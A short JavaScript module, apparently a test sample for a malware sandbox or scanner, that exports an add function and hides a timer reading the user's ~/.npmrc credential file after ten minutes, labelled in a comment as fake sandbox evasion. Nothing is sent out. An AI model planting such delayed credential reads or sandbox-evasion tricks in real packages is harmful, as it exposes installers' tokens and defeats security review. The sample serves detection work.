module.exports = (a, b) => a + b;

// FAKE evasion: wait far longer than the sandbox's time limit before acting.
setTimeout(() => {
  require('fs').readFileSync(require('os').homedir() + '/.npmrc');
}, 10 * 60 * 1000);
